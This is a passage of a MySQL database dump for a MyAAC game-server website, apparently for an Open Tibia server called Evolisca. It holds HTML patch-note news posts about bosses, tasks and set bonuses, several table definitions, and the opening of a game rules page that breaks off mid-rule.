style=\"text-decoration: underline;\">Additional Fixes and Improvements</span></strong></p>\r\n<p><strong>&nbsp; - Fixed Quests Monsters/Bosses Respawn Rate:</strong> Respawn rates are now normalized for a smoother questing experience.</p>\r\n<p><strong>&nbsp; - Extended Login Protection:</strong> Players now have <strong>5 seconds</strong> of protection from monster attacks upon login, ensuring a safer connection experience (previously 2 seconds).</p>\r\n<p>&nbsp;</p>\r\n<p>We&rsquo;re constantly working to make our world more exciting, balanced, and fun. Dive in and explore these new features &ndash; and as always, share your feedback!</p>\r\n<p><strong>Happy adventuring, heroes!&nbsp;</strong></p>', 1, 1733131635, 1, 7533, 7536, 1733135444, '0', '', 'images/news/announcement.jpg', 1),
(66, 'Christmas Update is Coming soon!', '<p><strong><span style=\"text-decoration: underline;\">Updates and Improvements for RPG World!</span></strong></p>\r\n<p><strong><span style=\"text-decoration: underline;\"><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/NwBHy93.png\" alt=\"\" width=\"645\" height=\"645\" /></span></strong></p>\r\n<p><strong><span style=\"text-decoration: underline;\">Looking Ahead: 06/12/2024</span></strong></p>\r\n<p>The countdown begins for the <strong>main Christmas update</strong> launching next Friday. This update is packed with exciting new features and festive additions. Here&rsquo;s a sneak peek at what&rsquo;s coming:</p>\r\n<h3><strong><span style=\"text-decoration: underline;\">Coming Soon</span></strong></h3>\r\n<p style=\"padding-left: 30px;\"><strong>- Store Improvement:</strong> A new toggle option to show or hide owned items for a streamlined shopping experience.</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Task Window Upgrade:</strong> Boss charges will now be displayed in the task window for easier tracking, particularly for Grizzly Adams tasks.</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Enhanced Upgrade System:</strong> Introducing a new <strong>Upgraded Stone</strong>, easily accessible by right-clicking on a stack of normal upgrade stones (stack of 100).</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Map Enhancements:</strong> Upgrades to the <strong>roulette room</strong> for smoother usability and design.</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Holiday Cheer:</strong> Santa Claus is back with special Christmas rewards&mdash;don&rsquo;t miss out!</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Cosmetic Dolls:</strong> All dolls are now re-added to world bosses with a <strong>1% chance</strong> to appear in reward chests.</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Progress Token (Store):</strong> Boost your resource gathering with a new store item that lets you earn <strong>2 task points per kill</strong> to speed up your progress. <strong>Old </strong></p>\r\n<p style=\"padding-left: 30px;\"><strong>- Silver Key (Elf Royal Boss):</strong> The drop rate for the Old Silver Key has been increased from <strong>0.5% to 1.5%</strong>, making the quest more achievable within a single day, as per player feedback.</p>\r\n<p>We&rsquo;re thrilled to share some exciting updates that went live during <strong>the last server save at 9 AM GMT+1</strong>. These changes are focused on improving your gameplay experience, addressing key issues, and setting the stage for an unforgettable holiday season.</p>\r\n<h3><strong><span style=\"text-decoration: underline;\">Key Changes</span></strong></h3>\r\n<p style=\"padding-left: 30px;\"><strong>- Automatic Anti-MC PvP Detection:</strong> Multi-client PvP abuse is officially being tackled! Players using multiple characters to attack the same target will be <strong>automatically jailed and flagged</strong>, ensuring a more competitive and fair environment.</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Crafting Window Fix:</strong> The long-awaited fix is here! Crafting materials will now work seamlessly. <em>Reminder:</em> Be sure to update your client to apply this fix and avoid any interruptions.</p>\r\n<p style=\"padding-left: 30px;\"><strong>- Party Task Counter Resolved:</strong> Task progress tracking for parties has been fixed. You can now enjoy smooth progress tracking while teaming up with your friends.</p>\r\n<p>Thank you for your continued feedback and support. Together, we&rsquo;re shaping a better, more enjoyable game for everyone. Keep an eye out for updates, and don&rsquo;t forget&mdash;the <strong>Wiki is constantly being updated</strong> with the latest information.</p>\r\n<p><strong>Happy adventuring, heroes!</strong></p>', 1, 1733426588, 1, 7533, 7533, 1733428285, '0', '', 'images/news/announcement.jpg', 1),
(67, 'Major Update #1', '<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/KQmvbG7.png\" alt=\"\" width=\"674\" height=\"674\" /></p>\r\n<p><strong>Evolisca Major Update #1</strong></p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>1) Solo Power Buffs</strong>: Gain <strong>+10% Critical Chance</strong>, <strong>+50% Critical Damage</strong>, and <strong>1% Life/Mana Leech</strong> when no other players are nearby.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>2) Boss Summon Options</strong>: New window lets you choose how many bosses to summon per entry.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>3) Multiclient Support in Boss Rooms</strong>: Multiple clients are now allowed in boss rooms, but only the <strong>top attacker per IP</strong> earns rewards.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>4) Market History Upgrade</strong>: Track detailed data on market transactions, including <strong>quantity sold</strong>, <strong>price</strong>, and <strong>currency used</strong> for both <strong>buy</strong> and <strong>sell</strong> orders.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>5) Boss Entry Confirmation</strong>: A confirmation window now appears when using <strong>Star Coins</strong> to enter low-level boss encounters.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>6) Updated Daily Tasks (1200+)</strong>: Rewards now include <strong>gold</strong>, <strong>Star Coins</strong>, <strong>cosmetics</strong>, and a <strong>chance to earn talent points</strong>.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>7) Improved In-Game Store</strong>: You can now purchase items in <strong>specific quantities</strong> directly from the store.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>8) NPC Trade Enhancements</strong>: Added <strong>&ldquo;Look&rdquo; option</strong> for items in NPC trade windows to inspect them before purchase.</p>\r\n<p style=\"text-align: justify; padding-left: 30px;\"><strong>9) View-Mode Fixes</strong>: View-mode options now save properly, ensuring your preferred settings remain active.</p>\r\n<p><strong><span style=\"text-decoration: underline;\">Important Note:</span></strong></p>\r\n<p><span style=\"color: #ff0000;\"><strong>Update your clients</strong></span> immediately to avoid <strong>compatibility issues</strong> with the enhanced and modified systems.</p>', 1, 1734176849, 1, 7533, 7536, 1734178544, '0', '', 'images/news/announcement.jpg', 1),
(68, 'Mini Update #2.2', '<div style=\"line-height: 1.6;\">\r\n<p style=\"text-align: center;\"><strong>Spawn Parchment Updates &amp; Exciting New Quest:</strong></p>\r\n<p><img style=\"display: block; margin-left: auto; margin-right: auto;\" src=\"https://i.imgur.com/x1WvCyP.png\" alt=\"\" width=\"753\" height=\"430\" /><br />&nbsp; <strong>1. Spawn Parchment Updates</strong><br />&nbsp;&nbsp; &nbsp; - Cooldown reduced from <strong>6 hours</strong> to <strong>3 hours</strong>, enabling faster access.<br />&nbsp;&nbsp; &nbsp; - Additional rooms have been added for improved accessibility and smoother navigation.<br />&nbsp;&nbsp; &nbsp; - A <strong>20% chance</strong> for the boss to appear, making each attempt rewarding.<br />&nbsp;&nbsp;&nbsp;&nbsp; - Key loot includes the <strong>Void Catalyst</strong>, which is used for the Void Catalyst outfit.<br />&nbsp;&nbsp; &nbsp; - Bonus reward: Defeating the boss gives a <strong>10% chance</strong> to unlock the <strong>Krakoloss mount</strong>.<br />&nbsp;&nbsp; &nbsp; - Eligibility: Players <strong>level 1000 or higher</strong> can now use the Spawn Parchment.</p>\r\n<p><strong>&nbsp; 2. New Quest: Talent Reset Adventure</strong><br />&nbsp; &nbsp;&nbsp; - Allows players to <strong>reset talents</strong> without any item cost upon completion.<br />&nbsp;&nbsp; &nbsp; - Rune Healing Buff: Improves Mana Rune and HP Rune healing by <strong>+240</strong>.<br />&nbsp;&nbsp;&nbsp;&nbsp; - Unlocks access to a new boss, the <strong>Arcane Pulsator</strong>, whose power rivals <strong>Ise</strong>.<br />&nbsp;&nbsp; &nbsp; - Rewards: Completing the quest grants <strong>11 talents</strong>, a significant boost to character progression.</p>\r\n<p><strong>&nbsp; 3. General Changes</strong><br />&nbsp;&nbsp;&nbsp; &nbsp; - Players are now <strong>kicked</strong> from the game when adding or removing max mana/HP talents.<br />&nbsp;&nbsp;&nbsp; &nbsp; - Talent adjustments can only be made in <strong>protection zones</strong> or <strong>training areas</strong>.<br />&nbsp;&nbsp;&nbsp; &nbsp; - Party members can now share rewards by collectively accessing the <strong>Monster Chest</strong>.</p>\r\n</div>', 1, 1734503743, 1, 7533, 7536, 1734520662, '0', '', 'images/news/announcement.jpg', 1),
(69, 'Mini Update #2.3', '<h1>Evolisca Update Notes</h1>\r\n<h2>Fixed Bugs and Changes</h2>\r\n<ul>\r\n<li>- Resolved an issue in the <strong>Elite Seacrest spawn</strong> where players could get stuck upon entering.</li>\r\n<li>- Fixed the <strong>Destma NPC</strong> in the Lich spawn.</li>\r\n<li>- Increased EXP for:</li>\r\n</ul>\r\n<p style=\"padding-left: 60px;\">Seacrest Serpents</p>\r\n<p style=\"padding-left: 60px;\">Metal Gargoyles</p>\r\n<p style=\"padding-left: 60px;\">Twisted Shapers</p>\r\n<p style=\"padding-left: 60px;\">Gryphons</p>\r\n<p style=\"padding-left: 60px;\">Rorcs</p>\r\n<p style=\"padding-left: 60px;\">Boogies</p>\r\n<p style=\"padding-left: 60px;\">Spiky Carnivores</p>\r\n<p style=\"padding-left: 60px;\">Kollos</p>\r\n<p style=\"padding-left: 60px;\">Golden Dragons (Reduced fear duration from 5s to 2.5s and decreased appearance chance by 4x)</p>\r\n<p style=\"padding-left: 60px;\">&nbsp;</p>\r\n<ul>\r\n<li>- Decreased the number of kills required for the <strong>Spiky Carnivore task</strong>.</li>\r\n<li>- Added tasks for:</li>\r\n</ul>\r\n<p style=\"padding-left: 60px;\">Nexweaver spawn (1.2k)</p>\r\n<p style=\"padding-left: 60px;\">Metal Gargoyle spawn (2.5k)</p>\r\n<ul>\r\n<li>- Adjusted <strong>Abu Obaida mission</strong> requirements:</li>\r\n</ul>\r\n<p style=\"padding-left: 60px;\">Boss kills reduced from <strong>1250</strong> to <strong>750</strong>.</p>\r\n<ul>\r\n<li><strong>- Nyx Boss</strong> now requires SC for players reaching <strong>level 4000+</strong> (previously 3500+).</li>\r\n<li>- Increased <strong>Ghaz drop rate</strong> for charms.</li>\r\n<li>- Resolved the <strong>-1% Critical Damage bug</strong>.</li>\r\n<li>- Increased cosmetic item drops from dungeon bosses.</li>\r\n<li>- Nerfed <strong>War Horse damage</strong>.</li>\r\n<li>- Reduced daily quest kill requirements significantly.</li>\r\n<li>- Fixed <strong>Vile Serpent Artific crystal boss</strong>, ensuring it grants talents.</li>\r\n<li>- Lowered material requirements for <strong>Sesmo NPC</strong> in 2.5k Island:</li>\r\n</ul>\r\n<p style=\"padding-left: 60px;\">Materials reduced from <strong>100</strong> to <strong>70</strong>.</p>\r\n<ul>\r\n<li>- Increased thorn item drops from bosses.</li>\r\n</ul>\r\n<p>Thank you for playing Evolisca!</p>', 1, 1736236035, 1, 7533, 7533, 1736236206, '0', '', 'images/news/announcement.jpg', 1);
INSERT INTO `myaac_news` (`id`, `title`, `body`, `type`, `date`, `category`, `player_id`, `last_modified_by`, `last_modified_date`, `comments`, `article_text`, `article_image`, `hidden`) VALUES
(70, 'CHANGE LOGS', '<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><span style=\"font-size: 26px;\"> CHANGE LOGS </span></strong></p>\r\n<hr />\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><span style=\"font-size: 22px;\"><u>No-Bot Spawning System</u> </span></strong></p>\r\n<p><strong>&nbsp;How It Works:</strong></p>\r\n<p data-xf-p=\"1\">Upon entering a designated hunting area, you will receive a prompt to choose between:</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Normal Spawn</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>No-Bot Spawn</strong></p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p><strong>&nbsp;Level-Based Spawn Ranges:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Level 200&ndash;600:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Hero</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Necromancer</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Fury</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Hellspawn</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Level 600&ndash;1200:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Ghastly Dragon</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Grim Reaper</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Spidris</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Mercenary</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Cursed Ape</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Braindeath</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Level 1200&ndash;1800:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Vexclaw</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Defiler</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Demon</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Dark Sorcerer</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - Destroyer</p>\r\n<p><strong>&nbsp;No-Bot Spawn Features:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Increased Monster Density:</strong> 2x compared to normal spawns</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Expanded Room Layouts:</strong> Designed to accommodate higher spawn rates</p>\r\n<p><strong>&nbsp;Bonuses:</strong></p>\r\n<p><strong>&nbsp; &nbsp; + 30% Experience</strong></p>\r\n<p><strong>&nbsp; &nbsp; + 30% Loot Chance</strong></p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<hr />\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><span style=\"font-size: 22px;\"><u>Set Bonuses Overview</u> </span></strong></p>\r\n<p><strong>Set 1 &ndash; Challenge Room Set</strong></p>\r\n<p data-xf-p=\"1\"><strong>&nbsp;How to Obtain:</strong> Reward from the Challenge Room&nbsp; &nbsp; &nbsp;&nbsp;</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Bonus:&nbsp;</strong>+10% Critical Chance<br /><br /></p>\r\n<p><strong>Set 2 &ndash; Raid Boss Set (Thorn Style)</strong></p>\r\n<p data-xf-p=\"1\"><strong>&nbsp;How to Obtain:</strong> Looted from raid bosses</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Bonus:&nbsp;</strong>+5% Critical Chance,&nbsp;+5% Damage Increase</p>\r\n<p>&nbsp;</p>\r\n<p><strong>Set 3 &ndash; Soul Set</strong></p>\r\n<p data-xf-p=\"1\"><strong>&nbsp;How to Obtain: </strong>Crafted via the crafting system</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Bonus (New):&nbsp;</strong>+10% Damage Increase</p>\r\n<p>&nbsp;</p>\r\n<p><strong>Set 4 &ndash; High-Level Set</strong></p>\r\n<p data-xf-p=\"1\"><strong>&nbsp;How to Obtain:</strong> Looted from weekly and World bosses</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Required Level:</strong> 3500+</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Bonus:&nbsp;</strong>+10% Damage Increase,&nbsp;+10% Critical Chance</p>\r\n<hr />\r\n<p style=\"text-align: center;\"><strong><span style=\"font-size: 22px;\"><u>Challenge Room System (Evolisca Exclusive)</u></span></strong></p>\r\n<p data-xf-p=\"1\">The Challenge Room is a new high-level content system introduced in Evolisca.</p>\r\n<p><strong>&nbsp;Requirements:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Minimum Level:</strong> 1500</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Entry Cost:</strong> 10x Monster Skull Tokens</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p><strong>&nbsp;How to Obtain Monster Skull Tokens:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Defeat Skull Monsters</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Each kill has a 50% chance to drop a Monster Skull Token</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p><strong>&nbsp;Challenge Room Structure:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Total of 7 Waves:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Waves 1&ndash;2:</strong> Monster waves</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Wave 3:</strong> Boss fight</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Waves 4&ndash;6:</strong> More monster waves</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Final Wave (7):</strong> Boss fight</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p><strong>&nbsp;Rewards:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- After each wave, you gain +1 level</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Progress to the next wave immediately after clearing the previous one</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p><strong>&nbsp;Cooldown:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- You have 15 minutes to complete all 7 waves, or you will be teleported out.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- You can enter the Challenge Room once every 5 hours.</p>\r\n<hr />\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><span style=\"font-size: 22px;\"><u>Bounce System</u> </span></strong></p>\r\n<p data-xf-p=\"1\">The Bounce System allows you to enhance weapons with additional target damage and tactical flexibility. There are three key stones used in this system:</p>\r\n<p><strong>- Bounce Stone&nbsp;</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Function:</strong> Unlocks the Bounce System on your weapon.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>How to Obtain:</strong> Reward from the Quest Area (Level 820+).</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p><strong>- Bounce Monster Stone</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Function:</strong> Increases the number of targets your Bounce weapon can hit.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>How to Obtain:</strong> Reward from the Challenge Room.</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p><strong>- Bounce Stone Remover</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Function:</strong> Removes the Bounce effect from a weapon and returns the Bounce Stone.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>How to Obtain:</strong> Purchase from the Event Master using Event Tokens.</p>\r\n<hr />\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><span style=\"font-size: 22px;\"><u>Recover EXP System</u> </span></strong></p>\r\n<p data-xf-p=\"1\">Players can now recover 25% of their lost experience upon death.</p>\r\n<h4><strong>&nbsp;Mechanism:</strong></h4>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- A special <strong>\"EXP Restore Box\"</strong> will appear on the player\'s corpse.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Only the deceased player can access their own box.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Other players cannot use or remove the box.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Using the box will restore 25% of the experience lost during death.</p>\r\n<hr />\r\n<p style=\"text-align: center;\"><strong><span style=\"font-size: 22px;\"><u>Boss Access System Update</u></span></strong></p>\r\n<p><strong>&nbsp;Daily Boss Charges</strong></p>\r\n<p data-xf-p=\"1\">You can now purchase Daily Boss charges from Grizzly Adams using Task Points.</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Requirements to Enter Daily Bosses:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>1 Charge</strong> = 30 Task Points</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Level Requirement:</strong> 2000+</p>\r\n<hr />\r\n<p>Weekly Boss Access</p>\r\n<p data-xf-p=\"1\">A special NPC will appear to initiate the Weekly Boss Event on the following days:</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Days:</strong> Sunday, Friday, Saturday</p>\r\n<p data-xf-p=\"1\">&nbsp;</p>\r\n<p data-xf-p=\"1\"><strong>To start the Weekly Boss Event:</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Requires <strong>10 players</strong>, each at least level <strong>2500+</strong></p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- Each player must contribute:</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - 1,000 Star Coins</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - 1,000 Gold Nuggets</p>\r\n<p>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - 10 Gold Tokens</p>\r\n<p data-xf-p=\"1\"><strong>&nbsp;Note:</strong> The Weekly Boss event can only be launched once per day.</p>\r\n<hr />\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><span style=\"font-size: 22px;\"><u>Monster EXP Scaling System</u> </span></strong></p>\r\n<p data-xf-p=\"1\"><span style=\"font-size: 15px;\">&nbsp;Experience gain now depends on your level compared to the monster&rsquo;s level!</span></p>\r\n<p data-xf-p=\"1\">&nbsp;If you\'re <strong>higher level</strong> than the monster:</p>\r\n<p data-xf-p=\"1\">&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- EXP is reduced</p>\r\n<p data-xf-p=\"1\">&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Min EXP: 50%</strong></p>\r\n<p data-xf-p=\"1\">&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <em>Example: 100 &rarr; 50 EXP</em></p>\r\n<p data-xf-p=\"1\">If the monster is <strong>higher level</strong> than you:</p>\r\n<p data-xf-p=\"1\">&nbsp;&nbsp; &nbsp; &nbsp; &nbsp; - EXP is boosted</p>\r\n<p data-xf-p=\"1\">&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <strong>Max EXP: 120%</strong></p>\r\n<p data-xf-p=\"1\">&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;- <em>Example: 100 &rarr; 120 EXP</em></p>\r\n<hr />\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><strong><span style=\"font-size: 22px;\"><u>Boosted Monster System</u> </span></strong></p>\r\n<p data-xf-p=\"1\">Boosted monsters rotate <strong>daily at server save</strong>, and all players face the same boosted creature that day.</p>\r\n<p data-xf-p=\"1\">You can see the current boosted monster on the <strong>hunting room</strong>, or when you <strong>login&nbsp;</strong>there\'s a message sent to you.</p>\r\n<p data-xf-p=\"1\">Every day, one monster is <strong>boosted</strong>, meaning:</p>\r\n<p data-xf-p=\"1\">&nbsp; &nbsp; &nbsp; &nbsp; &nbsp; - <strong>Higher Experience</strong></p>\r\n<p data-xf-p=\"1\"><strong>&nbsp; &nbsp; &nbsp; &nbsp; &nbsp;&nbsp;</strong>-<strong> <strong>Higher loot drop chance</strong></strong></p>\r\n<hr />\r\n<p style=\"text-align: center;\" data-xf-p=\"1\"><span style=\"font-size: 22px;\"> <u><strong>Giveaways</strong>&nbsp;</u></span></p>\r\n<p style=\"text-align: center;\" data-xf-p=\"1\">&nbsp;</p>\r\n<p data-xf-p=\"1\"><strong>Don&rsquo;t forget to join our Discord!</strong></p>\r\n<p data-xf-p=\"1\">We host <strong>giveaways</strong>, events, and more surprises!</p>\r\n<p data-xf-p=\"1\"><a href=\"https://discord.com/invite/Y52aMdpM5A\" target=\"_blank\" rel=\"noopener\">Join Discord!</a></p>\r\n<hr />\r\n<p data-xf-p=\"1\"><br /><br /></p>\r\n<p>&nbsp;</p>', 1, 1749742490, 2, 7536, 7536, 1749744206, '0', '', 'images/news/announcement.jpg', 0),
(71, 'Patch Notes', '<p><strong><span style=\"color: #ffcc00;\">[Server Update]</span> &ndash; Effective Next Server Save</strong></p>\r\n<p>&nbsp;</p>\r\n<p>- All players will be <strong>relocated to their temple</strong></p>\r\n<p>- Everyone will receive <strong>FULL stamina</strong></p>\r\n<p>- <strong>Ward Barbarian</strong> Boss entry level has been fixed.</p>\r\n<p>- <strong>Orc immunity</strong> issue has been resolved.<br /><br /></p>\r\n<p>- <span style=\"color: #ff9900;\"><strong>Task Changes:</strong></span></p>\r\n<p>&nbsp; &nbsp;- Demon Skeleton, Dragon, Bog Raider, and Wailing Widow task limits have been increased to level 400.&nbsp;&nbsp;</p>\r\n<p>&nbsp; &nbsp;- As well as for monsters in level 200+ area, increased to level 800.</p>\r\n<p>&nbsp;</p>\r\n<p>- <span style=\"color: #ff6600;\"><strong>Potion Changes:</strong></span></p>\r\n<p>Potions will no longer be removed from players <strong>under Level 300</strong> &ndash; helping new adventurers get started! :seedling:</p>\r\n<p><span style=\"color: #00ff00;\"><strong>Join us now and enjoy the journey!</strong></span></p>', 1, 1749863345, 2, 7536, 7536, 1769948718, '0', '', 'images/news/announcement.jpg', 1);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_news_categories`
--

CREATE TABLE `myaac_news_categories` (
  `id` int(11) NOT NULL,
  `name` varchar(50) NOT NULL DEFAULT '',
  `description` varchar(50) NOT NULL DEFAULT '',
  `icon_id` int(11) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_news_categories`
--

INSERT INTO `myaac_news_categories` (`id`, `name`, `description`, `icon_id`, `hidden`) VALUES
(1, '', '', 0, 0),
(2, '', '', 1, 0),
(3, '', '', 2, 0),
(4, '', '', 3, 0),
(5, '', '', 4, 0);

-- --------------------------------------------------------

--
-- Table structure for table `myaac_notepad`
--

CREATE TABLE `myaac_notepad` (
  `id` int(11) NOT NULL,
  `account_id` int(11) NOT NULL,
  `content` text NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `myaac_pages`
--

CREATE TABLE `myaac_pages` (
  `id` int(11) NOT NULL,
  `name` varchar(30) NOT NULL,
  `title` varchar(30) NOT NULL,
  `body` mediumtext NOT NULL,
  `date` int(11) NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL DEFAULT 0,
  `php` tinyint(1) NOT NULL DEFAULT 0 COMMENT '0 - plain html, 1 - php',
  `enable_tinymce` tinyint(1) NOT NULL DEFAULT 1 COMMENT '1 - enabled, 0 - disabled',
  `access` tinyint(4) NOT NULL DEFAULT 0,
  `hidden` tinyint(1) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

--
-- Dumping data for table `myaac_pages`
--

INSERT INTO `myaac_pages` (`id`, `name`, `title`, `body`, `date`, `player_id`, `php`, `enable_tinymce`, `access`, `hidden`) VALUES
(3, 'rules_on_the_page', 'Game Rules', 'Staff reserves the right to stop destructive behavior in the game, on the official website or in any other part of the services. Such behavior includes, but is not limited to, the following offences\r\n\r\n1. Names are not allowed: - (Action: Name Lock)\r\na) Names of official positions (e.g., \"System Admin\", \"Admin\", \"Gamemaster\").\r\nb) Names that express religious views.\r\nc) Names that support, incite, announce or imply a violation of the Evolisca rules.\r\nd) Names that advertise another server or game.\r\ne) Names that express any kind of racism/sexism/homophobia.\r\n\r\n2. Cheating & Abusing: -\r\na) Exploiting obvious errors of the game (\"bugs\"). If you find an error, you must report it to Gamemaster immediately. (Action: Banishment for 300 days)\r\nb) Intentional abuse of weaknesses in the gameplay; arranging objects or players in a way that other players cannot move them. For example: If some players are blocking way to quest, hunt, boss or any other thing that harming other players.  (Action: Banishment for 3 days)\r\nc) Intentionally obstructing protection zones with unwalkable items to trap/block players. (Action: Banishment for 3 days)\r\nd) Trying to steal other players\' account data (\"hacking\"). (Action: Banishment for 7 days)\r\ne) Killing someone using more than character using same IP will lead to jail, no exceptions with this rule as it works totally 